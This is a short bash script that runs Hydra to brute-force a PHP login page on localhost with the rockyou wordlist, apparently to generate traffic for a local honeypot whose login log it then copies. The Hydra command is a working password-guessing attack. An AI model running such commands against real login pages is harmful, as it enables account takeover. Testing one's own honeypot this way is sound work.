#!/bin/bash

# URL where the index.php is hosted
TARGET_URL="http://localhost/index.php"

# Run Hydra to simulate brute force attacks on the PHP login page
hydra -l admin -P /usr/share/wordlists/rockyou.txt localhost http-post-form "/index.php:username=^USER^&password=^PASS^&Login=Login:H=Cookie: security=low; PHPSESSID=7rgfq0q4032b7kbdd0b0d1cgel:Login failed! Invalid username or password." -V

sudo cp /var/www/html/login_attempts.txt ~/Desktop/honeypot/

